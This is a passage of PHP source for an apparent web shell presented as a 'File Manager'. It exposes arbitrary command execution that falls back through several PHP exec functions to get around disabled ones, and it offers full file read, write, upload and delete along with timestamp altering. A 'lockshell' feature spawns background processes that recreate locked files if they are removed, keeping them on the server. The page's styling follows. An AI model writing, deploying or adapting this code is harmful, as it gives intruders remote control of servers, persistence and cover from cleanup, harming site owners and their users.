                sendJSON(['error' => 'File not found']);
            }
            $ext = strtolower(pathinfo($path, PATHINFO_EXTENSION));
            $size = filesize($path);
            $isText = false;
            $content = '';
            $isBinary = false;
            $textExts = [
                'txt', 'php', 'js', 'css', 'html', 'htm', 'json', 'xml', 'yml', 'yaml',
                'md', 'sql', 'log', 'sh', 'bash', 'zsh', 'fish', 'py', 'rb', 'go', 'rs',
                'c', 'cpp', 'h', 'hpp', 'java', 'kt', 'kts', 'swift', 'pl', 'pm', 'lua',
                'env', 'htaccess', 'htpasswd', 'ini', 'conf', 'cfg', 'toml', 'gitignore',
                'dockerignore', 'dockerfile', 'makefile', 'csv', 'ts', 'tsx', 'jsx', 'vue',
                'scss', 'sass', 'less', 'bat', 'cmd', 'ps1', 'vbs', 'r', 'sqlite', 'db',
                'css', 'js', 'xml', 'svg', 'map'
            ];
            $imageExts = ['jpg', 'jpeg', 'png', 'gif', 'bmp', 'svg', 'webp', 'ico', 'tiff', 'heic'];
            if (in_array($ext, $textExts) || $raw) {
                $isText = true;
                if ($size > 50 * 1024 * 1024) {
                    $content = "// File too large (" . formatSize($size) . ")\n// Max editable size: 50MB\n// Use download to get full file";
                } else {
                    $content = @file_get_contents($path);
                    if ($content === false) {
                        $content = "// Failed to read file content";
                    } elseif (empty($content)) {
                        $content = "";
                    }
                }
            } elseif (in_array($ext, $imageExts)) {
                $isText = false;
                $isBinary = false;
            } else {
                $isBinary = true;
                $isText = true;
                if ($size > 10 * 1024 * 1024) {
                    $content = "// Binary file too large (" . formatSize($size) . ")\n// Max editable size: 10MB\n// Use download to get full file\n\n";
                    $content .= "// File info:\n";
                    $content .= "// Name: " . basename($path) . "\n";
                    $content .= "// Size: " . formatSize($size) . "\n";
                    $content .= "// Extension: .$ext\n";
                    $content .= "// Type: Binary file - EDIT AT YOUR OWN RISK!\n\n";
                    $content .= "// WARNING: Editing binary files can corrupt them!\n";
                    $content .= "// Only edit if you know what you're doing.\n\n";
                    $content .= "// Use the Download button to get the original file";
                } else {
                    $fileContent = @file_get_contents($path);
                    if ($fileContent !== false) {
                        $content = $fileContent;
                    } else {
                        $content = "// Cannot read binary file content\n// Use Download button to get the file";
                    }
                }
            }
            sendJSON([
                'success' => true,
                'path' => $path,
                'name' => basename($path),
                'is_text' => $isText,
                'is_image' => in_array($ext, $imageExts),
                'is_binary' => $isBinary,
                'size' => formatSize($size),
                'permissions' => $isWindows ? 'rwx' : substr(sprintf('%o', fileperms($path)), -4),
                'modified' => filemtime($path),
                'content' => $content,
                'ext' => $ext,
                'can_edit' => true
            ]);
            break;
        case 'save':
            $file = $_POST['file'] ?? '';
            $content = $_POST['content'] ?? '';
            $path = getFMAbsolutePath($file, $isWindows);
            if (!$path) {
                sendJSON(['error' => 'Invalid path']);
            }
            if (@file_put_contents($path, $content) !== false) {
                sendJSON(['success' => true]);
            } else {
                sendJSON(['error' => 'Failed to save']);
            }
            break;
        case 'delete':
            $target = $_POST['path'] ?? '';
            $path = getFMAbsolutePath($target, $isWindows);
            if (!$path) {
                sendJSON(['error' => 'Invalid path']);
            }
            $success = false;
            if (is_file($path)) {
                if ($isWindows) {
                    @chmod($path, 0666);
                }
                $success = @unlink($path);
            } elseif (is_dir($path)) {
                $success = deleteRecursive($path, $isWindows);
            }
            if ($success) {
                sendJSON(['success' => true]);
            } else {
                sendJSON(['error' => 'Delete failed']);
            }
            break;
        case 'deletemultiple':
            $targets = isset($_POST['paths']) ? json_decode($_POST['paths'], true) : [];
            if (empty($targets)) {
                sendJSON(['error' => 'No files selected']);
            }
            $results = [
                'success' => 0,
                'failed' => 0,
                'errors' => []
            ];
            foreach ($targets as $target) {
                $path = getFMAbsolutePath($target, $isWindows);
                if (!$path) {
                    $results['failed']++;
                    $results['errors'][] = "Invalid path: $target";
                    continue;
                }
                if (is_file($path)) {
                    if ($isWindows) {
                        @chmod($path, 0666);
                    }
                    if (@unlink($path)) {
                        $results['success']++;
                    } else {
                        $results['failed']++;
                        $results['errors'][] = "Failed to delete: " . basename($path);
                    }
                } elseif (is_dir($path)) {
                    if (deleteRecursive($path, $isWindows)) {
                        $results['success']++;
                    } else {
                        $results['failed']++;
                        $results['errors'][] = "Failed to delete folder: " . basename($path);
                    }
                }
            }
            sendJSON([
                'success' => $results['success'] > 0,
                'results' => $results,
                'message' => "Deleted {$results['success']} items" .
                            ($results['failed'] > 0 ? ", {$results['failed']} failed" : "")
            ]);
            break;
        case 'rename':
            $old = $_POST['old'] ?? '';
            $new = $_POST['new'] ?? '';
            $oldPath = getFMAbsolutePath($old, $isWindows);
            $dir = dirname($oldPath);
            $newPath = $dir . ($isWindows ? '\\' : '/') . $new;
            if (!$oldPath || file_exists($newPath)) {
                sendJSON(['error' => 'Invalid path or name exists']);
            }
            if (@rename($oldPath, $newPath)) {
                sendJSON(['success' => true]);
            } else {
                sendJSON(['error' => 'Rename failed']);
            }
            break;
        case 'mkdir':
            $dir = $_POST['dir'] ?? '';
            $name = $_POST['name'] ?? '';
            $path = getFMAbsolutePath($dir, $isWindows);
            $newPath = $path . ($isWindows ? '\\' : '/') . $name;
            if (!$path || file_exists($newPath)) {
                sendJSON(['error' => 'Invalid path or exists']);
            }
            if (@mkdir($newPath, 0755)) {
                sendJSON(['success' => true]);
            } else {
                sendJSON(['error' => 'Create failed']);
            }
            break;
        case 'touch':
            $dir = $_POST['dir'] ?? '';
            $name = $_POST['name'] ?? '';
            $path = getFMAbsolutePath($dir, $isWindows);
            $newPath = $path . ($isWindows ? '\\' : '/') . $name;
            if (!$path || file_exists($newPath)) {
                sendJSON(['error' => 'Invalid path or file exists']);
            }
            if (@touch($newPath)) {
                sendJSON(['success' => true]);
            } else {
                sendJSON(['error' => 'Create failed']);
            }
            break;
        case 'chmod':
            $target = $_POST['path'] ?? '';
            $mode = $_POST['mode'] ?? '';
            $path = getFMAbsolutePath($target, $isWindows);
            if (!$path || !file_exists($path)) {
                sendJSON(['error' => 'Invalid path']);
            }
            if (changePermissions($path, $mode)) {
                sendJSON(['success' => true]);
            } else {
                sendJSON(['error' => 'Change permissions failed']);
            }
            break;
        case 'touchdate':
            $target = $_POST['path'] ?? '';
            $date = $_POST['date'] ?? '';
            $path = getFMAbsolutePath($target, $isWindows);
            if (!$path || !file_exists($path)) {
                sendJSON(['error' => 'Invalid path']);
            }
            if (changeTimestamp($path, $date)) {
                sendJSON(['success' => true]);
            } else {
                sendJSON(['error' => 'Change timestamp failed']);
            }
            break;
        case 'upload':
            $dir = $_POST['dir'] ?? '';
            $path = getFMAbsolutePath($dir, $isWindows);
            if (!$path || !is_dir($path)) {
                sendJSON(['error' => 'Invalid directory']);
            }
            if (!isset($_FILES['file'])) {
                sendJSON(['error' => 'No file uploaded']);
            }
            $results = [
                'success' => 0,
                'failed' => 0,
                'errors' => [],
                'uploaded' => []
            ];
            $files = $_FILES['file'];
            if (!is_array($files['name'])) {
                $files = [
                    'name' => [$files['name']],
                    'type' => [$files['type']],
                    'tmp_name' => [$files['tmp_name']],
                    'error' => [$files['error']],
                    'size' => [$files['size']]
                ];
            }
            $fileCount = count($files['name']);
            for ($i = 0; $i < $fileCount; $i++) {
                $fileName = basename($files['name'][$i]);
                $fileTmp = $files['tmp_name'][$i];
                $fileError = $files['error'][$i];
                $fileSize = $files['size'][$i];
                if ($fileError !== UPLOAD_ERR_OK) {
                    $results['failed']++;
                    $errorMsg = getUploadError($fileError);
                    $results['errors'][] = "{$fileName}: {$errorMsg}";
                    continue;
                }
                $maxSize = 100 * 1024 * 1024;
                if ($fileSize > $maxSize) {
                    $results['failed']++;
                    $results['errors'][] = "{$fileName}: File too large (max 100MB)";
                    continue;
                }
                $safeFileName = preg_replace('/[^\w\.\-]/', '_', $fileName);
                $dest = $path . ($isWindows ? '\\' : '/') . $safeFileName;
                $counter = 1;
                $originalName = $safeFileName;
                while (file_exists($dest)) {
                    $info = pathinfo($originalName);
                    $safeFileName = $info['filename'] . '_' . $counter . '.' . ($info['extension'] ?? '');
                    $dest = $path . ($isWindows ? '\\' : '/') . $safeFileName;
                    $counter++;
                }
                if (@move_uploaded_file($fileTmp, $dest)) {
                    $results['success']++;
                    $results['uploaded'][] = $safeFileName;
                    @chmod($dest, 0644);
                } else {
                    $results['failed']++;
                    $results['errors'][] = "Failed to upload '{$fileName}'";
                }
            }
            if ($results['success'] > 0) {
                sendJSON([
                    'success' => true,
                    'message' => "Uploaded {$results['success']} file(s)" .
                                 ($results['failed'] > 0 ? ", {$results['failed']} failed" : ""),
                    'results' => $results
                ]);
            } else {
                sendJSON([
                    'error' => 'Upload failed: ' . implode(', ', array_slice($results['errors'], 0, 3)),
                    'results' => $results
                ]);
            }
            break;
        case 'zip':
            $targets = isset($_POST['targets']) ? json_decode($_POST['targets'], true) : [];
            $dir = $_POST['dir'] ?? '';
            $name = $_POST['name'] ?? 'archive.zip';
            $path = getFMAbsolutePath($dir, $isWindows);
            if (!$path || !is_dir($path)) {
                sendJSON(['error' => 'Invalid directory']);
            }
            if (!class_exists('ZipArchive')) {
                sendJSON(['error' => 'ZipArchive not available']);
            }
            $zipPath = $path . ($isWindows ? '\\' : '/') . $name;
            $zip = new ZipArchive();
            if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
                sendJSON(['error' => 'Cannot create zip']);
            }
            foreach ($targets as $target) {
                $absPath = getFMAbsolutePath($target, $isWindows);
                if (!$absPath) continue;
                if (is_file($absPath)) {
                    $zip->addFile($absPath, basename($absPath));
                } elseif (is_dir($absPath)) {
                    $zip->addEmptyDir(basename($absPath));
                    addFolderToZip($absPath, $zip, basename($absPath) . '/');
                }
            }
            $zip->close();
            sendJSON(['success' => true, 'archive' => $name]);
            break;
        case 'move':
            $sources = isset($_POST['sources']) ? json_decode($_POST['sources'], true) : [];
            $destination = $_POST['destination'] ?? '';
            if (empty($sources)) {
                sendJSON(['error' => 'No sources specified']);
            }
            $destPath = getFMAbsolutePath($destination, $isWindows);
            if (!$destPath || !is_dir($destPath)) {
                sendJSON(['error' => 'Destination is not a valid directory']);
            }
            $results = [
                'success' => 0,
                'failed' => 0,
                'errors' => []
            ];
            foreach ($sources as $source) {
                $srcPath = getFMAbsolutePath($source, $isWindows);
                if (!$srcPath) {
                    $results['failed']++;
                    $results['errors'][] = "Invalid source: $source";
                    continue;
                }
                $baseName = basename($srcPath);
                $destFullPath = $destPath . ($isWindows ? '\\' : '/') . $baseName;
                $counter = 1;
                $originalDest = $destFullPath;
                while (file_exists($destFullPath)) {
                    $info = pathinfo($originalDest);
                    $newName = $info['filename'] . '_' . $counter . (isset($info['extension']) ? '.' . $info['extension'] : '');
                    $destFullPath = $destPath . ($isWindows ? '\\' : '/') . $newName;
                    $counter++;
                }
                if (@rename($srcPath, $destFullPath)) {
                    $results['success']++;
                } else {
                    $results['failed']++;
                    $results['errors'][] = "Failed to move: $baseName";
                }
            }
            sendJSON([
                'success' => $results['success'] > 0,
                'results' => $results,
                'message' => "Moved {$results['success']} item(s)" .
                            ($results['failed'] > 0 ? ", {$results['failed']} failed" : "")
            ]);
            break;
        case 'copy':
            $sources = isset($_POST['sources']) ? json_decode($_POST['sources'], true) : [];
            $destination = $_POST['destination'] ?? '';
            if (empty($sources)) {
                sendJSON(['error' => 'No sources specified']);
            }
            $destPath = getFMAbsolutePath($destination, $isWindows);
            if (!$destPath || !is_dir($destPath)) {
                sendJSON(['error' => 'Destination is not a valid directory']);
            }
            $results = [
                'success' => 0,
                'failed' => 0,
                'errors' => []
            ];
            foreach ($sources as $source) {
                $srcPath = getFMAbsolutePath($source, $isWindows);
                if (!$srcPath) {
                    $results['failed']++;
                    $results['errors'][] = "Invalid source: $source";
                    continue;
                }
                $baseName = basename($srcPath);
                $destFullPath = $destPath . ($isWindows ? '\\' : '/') . $baseName;
                $counter = 1;
                $originalDest = $destFullPath;
                while (file_exists($destFullPath)) {
                    $info = pathinfo($originalDest);
                    $newName = $info['filename'] . '_copy' . $counter . (isset($info['extension']) ? '.' . $info['extension'] : '');
                    $destFullPath = $destPath . ($isWindows ? '\\' : '/') . $newName;
                    $counter++;
                }
                if (is_file($srcPath)) {
                    if (@copy($srcPath, $destFullPath)) {
                        $results['success']++;
                    } else {
                        $results['failed']++;
                        $results['errors'][] = "Failed to copy file: $baseName";
                    }
                } elseif (is_dir($srcPath)) {
                    if (copyDirectory($srcPath, $destFullPath, $isWindows)) {
                        $results['success']++;
                    } else {
                        $results['failed']++;
                        $results['errors'][] = "Failed to copy folder: $baseName";
                    }
                }
            }
            sendJSON([
                'success' => $results['success'] > 0,
                'results' => $results,
                'message' => "Copied {$results['success']} item(s)" .
                            ($results['failed'] > 0 ? ", {$results['failed']} failed" : "")
            ]);
            break;
        case 'unzip':
            $file = $_POST['file'] ?? '';
            $dir = $_POST['dir'] ?? '';
            $zipPath = getFMAbsolutePath($file, $isWindows);
            $destPath = getFMAbsolutePath($dir, $isWindows);
            if (!$zipPath || !is_file($zipPath) || !$destPath || !is_dir($destPath)) {
                sendJSON(['error' => 'Invalid paths']);
            }
            if (!class_exists('ZipArchive')) {
                sendJSON(['error' => 'ZipArchive not available']);
            }
            $zip = new ZipArchive();
            if ($zip->open($zipPath) !== true) {
                sendJSON(['error' => 'Cannot open archive']);
            }
            if ($zip->extractTo($destPath)) {
                $zip->close();
                sendJSON(['success' => true]);
            } else {
                $zip->close();
                sendJSON(['error' => 'Extract failed']);
            }
            break;
        case 'execute':
            $command = $_POST['command'] ?? '';
            $path = $_POST['dir'] ?? $_SESSION['terminal_current_dir'] ?? __DIR__;
            $_SESSION['terminal_current_dir'] = $path;
            if ($isWindows) {
                $path = normalizePath($path, $isWindows);
            }
            if (!$path || !is_dir($path)) {
                $path = __DIR__;
                if ($isWindows) {
                    $path = normalizePath($path, $isWindows);
                }
                $_SESSION['terminal_current_dir'] = $path;
            }
            $output = '';
            $method = 'none';
            $return_var = 0;
            $changed_dir = false;
            $command = trim($command);
            if ($isWindows) {
                $result = executeWindowsCommand($command, $path);
                if (isset($result['changed']) && $result['changed']) {
                    $_SESSION['terminal_current_dir'] = $result['dir'];
                    setcookie('terminal_current_dir', $result['dir'], time() + (86400 * 30), "/");
                    $path = $result['dir'];
                }
                $output = $result['output'];
                $return_var = $result['return_var'] ?? 0;
                $method = 'windows_cmd';
            } else {
                if (preg_match('/^\s*cd\s+(.+)$/', $command, $matches)) {
                    $new_dir = trim($matches[1], " \t\n\r\0\x0B\"'");
                    if ($new_dir === '~' || $new_dir === '~/' || $new_dir === '$HOME') {
                        $new_dir = getenv('HOME') ?: '/';
                    } elseif ($new_dir === '-') {
                        $output = "cd: OLDPWD not set\n";
                        $changed_dir = false;
                    } else {
                        if ($new_dir[0] !== '/') {
                            $new_dir = $path . '/' . $new_dir;
                        }
                        $new_dir = realpath($new_dir);
                        if ($new_dir && is_dir($new_dir) && is_readable($new_dir)) {
                            $_SESSION['terminal_current_dir'] = $new_dir;
                            setcookie('terminal_current_dir', $new_dir, time() + (86400 * 30), "/");
                            $path = $new_dir;
                            $changed_dir = true;
                            $output = "";
                        } else {
                            $output = "cd: {$matches[1]}: No such file or directory\n";
                        }
                    }
                    sendJSON([
                        'success' => true,
                        'output' => $output,
                        'method' => 'cd',
                        'dir' => $path,
                        'return_var' => $changed_dir ? 0 : 1,
                        'changed_dir' => $changed_dir
                    ]);
                }
                if (empty($command)) {
                    $command = 'pwd';
                }
                $old_cwd = getcwd();
                @chdir($path);
                if (function_exists('proc_open') && !in_array('proc_open', explode(',', ini_get('disable_functions')))) {
                    $descriptorspec = [
                        0 => ['pipe', 'r'],
                        1 => ['pipe', 'w'],
                        2 => ['pipe', 'w']
                    ];
                    $process = @proc_open($command, $descriptorspec, $pipes);
                    if (is_resource($process)) {
                        fclose($pipes[0]);
                        $output = stream_get_contents($pipes[1]);
                        $errors = stream_get_contents($pipes[2]);
                        fclose($pipes[1]);
                        fclose($pipes[2]);
                        proc_close($process);
                        if (!empty($errors)) {
                            $output .= $errors;
                        }
                        if (!empty($output)) $method = 'proc_open';
                    }
                }
                if (empty($output) && function_exists('shell_exec') && !in_array('shell_exec', explode(',', ini_get('disable_functions')))) {
                    $output = @shell_exec($command . ' 2>&1');
                    $method = 'shell_exec';
                }
                if (empty($output) && function_exists('exec')) {
                    $outputArray = [];
                    @exec($command . ' 2>&1', $outputArray, $return_var);
                    $output = implode("\n", $outputArray);
                    if (!empty($output)) $method = 'exec';
                }
                if (empty($output) && function_exists('system')) {
                    ob_start();
                    @system($command . ' 2>&1', $return_var);
                    $output = ob_get_clean();
                    if (!empty($output)) $method = 'system';
                }
                if (empty($output) && function_exists('passthru')) {
                    ob_start();
                    @passthru($command . ' 2>&1', $return_var);
                    $output = ob_get_clean();
                    if (!empty($output)) $method = 'passthru';
                }
            }
            sendJSON([
                'success' => true,
                'output' => $output,
                'method' => $method,
                'dir' => $path,
                'return_var' => $return_var
            ]);
            break;
        case 'getinfo':
            $target = $_GET['path'] ?? '';
            $path = getFMAbsolutePath($target, $isWindows);
            if (!$path || !file_exists($path)) {
                sendJSON(['error' => 'File not found']);
            }
            sendJSON([
                'success' => true,
                'name' => basename($path),
                'path' => $path,
                'type' => is_dir($path) ? 'dir' : 'file',
                'size' => filesize($path),
                'size_fmt' => formatSize(filesize($path)),
                'modified' => filemtime($path),
                'permissions' => $isWindows ? 'rwx' : substr(sprintf('%o', fileperms($path)), -4),
                'owner' => function_exists('posix_getpwuid') ? @posix_getpwuid(fileowner($path))['name'] : ($isWindows ? 'Windows' : ''),
                'group' => function_exists('posix_getgrgid') ? @posix_getgrgid(filegroup($path))['name'] : ($isWindows ? 'Users' : '')
            ]);
            break;
        case 'lockshell':
            try {
                // Bersihkan buffer
                while (ob_get_level()) ob_end_clean();
                ob_start();
                
                $target = $_POST['path'] ?? '';
                $path = getFMAbsolutePath($target, $isWindows);
                
                if (!$path || !file_exists($path)) {
                    sendJSON(['error' => 'Invalid path']);
                }
                
                $isDir = is_dir($path);
                $sessionDir = sys_get_temp_dir() . "/.sessions";
                if (!is_dir($sessionDir) && !mkdir($sessionDir, 0755, true)) {
                    sendJSON(['error' => 'Cannot create session dir']);
                }
                
                $fileHash = md5($path);
                
                if ($isDir) {
                    // LOCK FOLDER
                    $handlerFile = $sessionDir . "/" . $fileHash . "-folder-handler";
                    $pidFile = $sessionDir . "/" . $fileHash . ".pid";
                    
                    @unlink($handlerFile);
                    @unlink($pidFile);
                    
                    if (!@chmod($path, 0444)) {
                        sendJSON(['error' => 'Failed to lock folder (permission denied)']);
                    }
                    
                    $handler = '<?php
                        $targetPath="' . addslashes($path) . '";
                        $perms=0444;
                        while(true){
                            if(!is_dir($targetPath)){
                                @mkdir($targetPath,0755,true);
                                @chmod($targetPath,$perms);
                            }
                            usleep(500000);
                        }
                        ?>';
                    
                    if (file_put_contents($handlerFile, $handler) === false) {
                        sendJSON(['error' => 'Failed to create handler file']);
                    }
                    
                    if (strtoupper(substr(PHP_OS, 0, 3)) === "WIN") {
                        pclose(popen("start /B php \"$handlerFile\"", "r"));
                    } else {
                        @chmod($handlerFile, 0755);
                        shell_exec(PHP_BINARY . " \"$handlerFile\" > /dev/null 2>&1 & echo $! > \"$pidFile\"");
                    }
                    
                    sendJSON(['success' => true, 'message' => 'Folder locked with background process', 'shell_locked' => true, 'is_dir' => true]);
                }
                
                // LOCK FILE
                $textFile = $sessionDir . "/" . $fileHash . "-text";
                $handlerFile = $sessionDir . "/" . $fileHash . "-handler";
                $pidFile = $sessionDir . "/" . $fileHash . ".pid";
                
                @unlink($textFile);
                @unlink($handlerFile);
                @unlink($pidFile);
                
                if (!@copy($path, $textFile)) {
                    sendJSON(['error' => 'Cannot copy file to session']);
                }
                
                if (!@chmod($path, 0444)) {
                    sendJSON(['error' => 'Failed to lock file (permission denied)']);
                }
                
                $handler = '<?php
                    $target="' . addslashes($path) . '";
                    $source="' . addslashes($textFile) . '";
                    while(true){
                        if(!file_exists($target)){
                            @file_put_contents($target,@file_get_contents($source));
                            @chmod($target,0444);
                        }
                        usleep(500000);
                    }
                    ?>';
                
                if (file_put_contents($handlerFile, $handler) === false) {
                    sendJSON(['error' => 'Failed to create handler file']);
                }
                
                if (strtoupper(substr(PHP_OS, 0, 3)) === "WIN") {
                    pclose(popen("start /B php \"$handlerFile\"", "r"));
                } else {
                    @chmod($handlerFile, 0755);
                    shell_exec(PHP_BINARY . " \"$handlerFile\" > /dev/null 2>&1 & echo $! > \"$pidFile\"");
                }
                
                sendJSON(['success' => true, 'message' => 'Lockshell deployed', 'shell_locked' => true, 'is_dir' => false]);
                
            } catch (Exception $e) {
                sendJSON(['error' => 'Exception: ' . $e->getMessage()]);
            }
            break;
            
        case 'unlockshell':
            try {
                // Bersihkan buffer
                while (ob_get_level()) ob_end_clean();
                ob_start();
                
                $target = $_POST['path'] ?? '';
                $path = getFMAbsolutePath($target, $isWindows);
                
                if (!$path || !file_exists($path)) {
                    sendJSON(['error' => 'Invalid path']);
                }
                
                $isDir = is_dir($path);
                $sessionDir = sys_get_temp_dir() . "/.sessions";
                $fileHash = md5($path);
                
                if ($isDir) {
                    // UNLOCK FOLDER
                    $handlerFile = $sessionDir . "/" . $fileHash . "-folder-handler";
                    $pidFile = $sessionDir . "/" . $fileHash . ".pid";
                    
                    if (strtoupper(substr(PHP_OS, 0, 3)) === "WIN") {
                        @exec("taskkill /F /FI \"WINDOWTITLE eq php*\" 2>NUL");
                    } else {
                        if (file_exists($pidFile)) {
                            $pid = trim(file_get_contents($pidFile));
                            if (is_numeric($pid)) {
                                shell_exec("kill -9 $pid 2>/dev/null");
                            }
                            @unlink($pidFile);
                        }
                        if (file_exists($handlerFile)) {
                            @unlink($handlerFile);
                        }
                    }
                    
                    if (!@chmod($path, 0755)) {
                        sendJSON(['error' => 'Failed to unlock folder (permission denied)']);
                    }
                    
                    sendJSON(['success' => true, 'message' => 'Folder unlocked successfully', 'shell_locked' => false, 'is_dir' => true]);
                }
                
                // UNLOCK FILE
                $handlerFile = $sessionDir . "/" . $fileHash . "-handler";
                $pidFile = $sessionDir . "/" . $fileHash . ".pid";
                $textFile = $sessionDir . "/" . $fileHash . "-text";
                
                if (strtoupper(substr(PHP_OS, 0, 3)) === "WIN") {
                    @exec("taskkill /F /FI \"WINDOWTITLE eq php*\" 2>NUL");
                } else {
                    if (file_exists($pidFile)) {
                        $pid = trim(file_get_contents($pidFile));
                        if (is_numeric($pid)) {
                            shell_exec("kill -9 $pid 2>/dev/null");
                        }
                        @unlink($pidFile);
                    }
                    if (file_exists($handlerFile)) {
                        @unlink($handlerFile);
                    }
                }
                
                if (file_exists($textFile)) {
                    @copy($textFile, $path);
                    @unlink($textFile);
                }
                
                if (!@chmod($path, 0644)) {
                    sendJSON(['error' => 'Failed to unlock file (permission denied)']);
                }
                
                sendJSON(['success' => true, 'message' => 'Lockshell killed', 'shell_locked' => false, 'is_dir' => false]);
                
            } catch (Exception $e) {
                sendJSON(['error' => 'Exception: ' . $e->getMessage()]);
            }
            break;
        case 'sync_terminal_dir':
            $dir = $_GET['dir'] ?? '';
            if (empty($dir)) {
                sendJSON(['error' => 'Directory not specified']);
            }
            $dir = getRealPath($dir, $isWindows);
            if (!is_dir($dir)) {
                sendJSON(['error' => 'Invalid directory']);
            }
            $_SESSION['terminal_current_dir'] = $dir;
            setcookie('terminal_current_dir', $dir, time() + (86400 * 30), "/");
            sendJSON(['success' => true, 'dir' => $dir]);
            break;
        default:
            sendJSON(['error' => 'Unknown action']);
    }
    exit;
}

function copyDirectory($source, $destination, $isWindows) {
    if (!is_dir($source)) {
        return false;
    }
    if (!is_dir($destination)) {
        if (!@mkdir($destination, 0755, true)) {
            return false;
        }
    }
    $items = @scandir($source);
    if ($items === false) {
        return false;
    }
    foreach ($items as $item) {
        if ($item == '.' || $item == '..') continue;
        $srcPath = $source . ($isWindows ? '\\' : '/') . $item;
        $dstPath = $destination . ($isWindows ? '\\' : '/') . $item;
        if (is_dir($srcPath)) {
            if (!copyDirectory($srcPath, $dstPath, $isWindows)) {
                return false;
            }
        } else {
            if (!@copy($srcPath, $dstPath)) {
                return false;
            }
            @chmod($dstPath, 0644);
        }
    }
    return true;
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=yes, viewport-fit=cover">
    <title>⚡ File Manager </title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <script src="https://cdnjs.cloudflare.com/ajax/libs/ace/1.4.14/ace.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/ace/1.4.14/ext-language_tools.js"></script>
<style>
@import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
* { margin: 0; padding: 0; box-sizing: border-box; }
body { background: #0f172a; color: #e2e8f0; font-family: system-ui, -apple-system, 'Segoe UI', Roboto, sans-serif; }
.glass { background: rgba(30, 41, 59, 0.9); backdrop-filter: blur(10px); border: 1px solid rgba(255,255,255,0.1); }
.scroll-custom::-webkit-scrollbar { width: 8px; height: 8px; }
.scroll-custom::-webkit-scrollbar-track { background: #1e293b; }
.scroll-custom::-webkit-scrollbar-thumb { background: #475569; border-radius: 4px; }
.scroll-custom::-webkit-scrollbar-thumb:hover { background: #64748b; }
.file-row:hover { background: rgba(59, 130, 246, 0.1); }
.btn { padding: 0.3rem 1rem; border-radius: 0.375rem; font-weight: 500; transition: all 0.2s; display: inline-flex; align-items: center; gap: 0.5rem; border: none; cursor: pointer; }
.btn-primary { background: #3b82f6; color: white; }
.btn-primary:hover { background: #2563eb; transform: translateY(-1px); }
.btn-secondary { background: #475569; color: white; }
.btn-secondary:hover { background: #64748b; transform: translateY(-1px); }
.btn-danger { background: #ef4444; color: white; }
.btn-danger:hover { background: #dc2626; transform: translateY(-1px); }
.btn-success { background: #10b981; color: white; }
.btn-success:hover { background: #059669; transform: translateY(-1px); }
.btn-warning { background: #f59e0b; color: white; }
.btn-warning:hover { background: #d97706; transform: translateY(-1px); }
.toast { animation: slideIn 0.3s ease; z-index: 999999; position: relative; box-shadow: 0 10px 25px -5px rgba(0,0,0,0.5); border-radius: 0.5rem; }
#toasts { position: fixed; top: 20px; right: 20px; z-index: 9999999; display: flex; flex-direction: column; gap: 10px; }
@keyframes slideIn { from { transform: translateX(100%); opacity: 0; } to { transform: translateX(0); opacity: 1; } }
.terminal { font-family: 'Courier New', 'Fira Code', monospace; font-size: 13px; }
.prompt { color: #10b981; }
.output { color: #cbd5e1; white-space: pre-wrap; word-break: break-all; }
.error { color: #f87171; }
.progress-bar { height: 6px; background: linear-gradient(90deg, #3b82f6, #10b981); border-radius: 3px; transition: width 0.3s; }
.permission-bits { font-family: 'Courier New', monospace; cursor: pointer; transition: all 0.2s; }
.permission-bits:hover { opacity: 0.8; }
.permission-writable { color: #10b981; background: rgba(16, 185, 129, 0.15); border-left: 3px solid #10b981; font-weight: 600; }
.permission-locked { color: #f59e0b; background: rgba(245, 158, 11, 0.15); border-left: 3px solid #f59e0b; font-weight: 600; }
.dropdown { position: relative; display: inline-block; }
.dropdown-content { display: none; position: absolute; top: 100%; right: 0; margin-top: 8px; background: #1e293b; min-width: 280px; max-width: 90vw; max-height: 450px; overflow-y: auto; border-radius: 12px; border: 1px solid #334155; box-shadow: 0 25px 50px -12px rgba(0,0,0,0.5); z-index: 99999; }
.dropdown-content.show { display: block; animation: dropdownFadeIn 0.2s ease; }
@keyframes dropdownFadeIn { from { opacity: 0; transform: translateY(-10px); } to { opacity: 1; transform: translateY(0); } }
.dropdown-item { display: flex; align-items: center; gap: 12px; padding: 10px 16px; color: #e2e8f0; font-size: 13px; cursor: pointer; transition: all 0.2s; border-bottom: 1px solid #334155; }
.dropdown-item:last-child { border-bottom: none; }
.dropdown-item:hover { background: #3b82f6; color: white; }
.dropdown-item i { width: 20px; text-align: center; }
.dropdown-divider { height: 1px; background: #334155; margin: 4px 0; }
.dropdown-content::-webkit-scrollbar { width: 6px; }
.dropdown-content::-webkit-scrollbar-track { background: #0f172a; border-radius: 10px; }
.dropdown-content::-webkit-scrollbar-thumb { background: #3b82f6; border-radius: 10px; }
.gs-modal-overlay { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.85); z-index: 1000000; display: flex; align-items: center; justify-content: center; }
.gs-modal-content { background: #1e1e2e; border-radius: 16px; padding: 24px; min-width: 320px; max-width: 90vw; border: 2px solid #00ff00; position: relative; box-shadow: 0 0 50px rgba(0,255,0,0.3); }
.gs-modal-close { position: absolute; top: 12px; right: 16px; background: none; border: none; color: #fff; font-size: 28px; cursor: pointer; opacity: 0.7; transition: all 0.2s; }
.gs-modal-close:hover { opacity: 1; color: #ff4444; }
.gs-modal-title { color: #00ff00; font-size: 20px; margin-bottom: 20px; font-weight: bold; }
.gs-modal-code { background: #0d0d0d; padding: 15px; border-radius: 8px; margin-bottom: 20px; word-break: break-all; font-family: monospace; font-size: 12px; color: #00ff00; max-height: 200px; overflow: auto; }
.gs-modal-buttons { display: flex; gap: 12px; flex-wrap: wrap; }
.gs-modal-btn { flex: 1; padding: 10px; border-radius: 8px; font-weight: bold; cursor: pointer; text-align: center; transition: all 0.2s; }
.gs-modal-btn-copy { background: #00ff00; color: #000; }
.gs-modal-btn-copy:hover { background: #00cc00; transform: scale(1.02); }
.gs-modal-btn-close { background: #333; color: #fff; }
.gs-modal-btn-close:hover { background: #555; }
.windows-only { display: <?php echo $isWindows ? 'inline-flex' : 'none'; ?>; }
.linux-only { display: <?php echo $isWindows ? 'none' : 'inline-flex'; ?>; }
